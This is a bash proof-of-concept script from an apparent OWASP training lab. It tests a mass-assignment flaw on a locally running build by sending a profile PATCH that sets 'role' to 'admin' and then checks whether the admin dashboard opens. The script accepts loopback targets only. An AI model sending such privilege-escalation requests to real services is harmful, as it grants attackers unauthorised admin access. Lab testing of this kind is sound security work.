#!/usr/bin/env bash
# ARES OWASP Lab 005: single-target three-state PoC (spec "Single-target three-state PoC").
#
# Usage: poc_target.sh BASE_URL
# Attacks ONE already-running build once and prints exactly one line on stdout:
#   reproduced      (exit 0)  a member self-promotes to admin via mass assignment
#   not_reproduced  (exit 1)  no side effect, and the service is still reachable
#   inconclusive    (exit 2)  target unreachable, crashed or timed out, or bad arguments
# Diagnostics go to stderr. Benign PoC only; loopback targets only (RoE allowlist).
# The full reproduce+fix demo stays in poc.sh, which is unchanged.
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then
  echo "poc_target: BASE_URL must be a loopback base URL, e.g. http://127.0.0.1:4001" >&2
  verdict inconclusive
fi
BASE="${BASE%/}"
# Any HTTP response (whatever the status) means the service is reachable.
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
req -o /dev/null -X PATCH "$BASE/api/profile" -H 'Authorization: Bearer tok_mallory' \
  -H 'Content-Type: application/json' -d '{"display_name":"Mallory","role":"admin"}' || verdict inconclusive
ATTACK=$(req "$BASE/api/admin/stats" -H 'Authorization: Bearer tok_mallory') || verdict inconclusive
echo "$ATTACK" | grep -q 'ADMIN DASHBOARD' && verdict reproduced
# No side effect: blocked only if the service is still reachable (not crashed).
up || verdict inconclusive
verdict not_reproduced
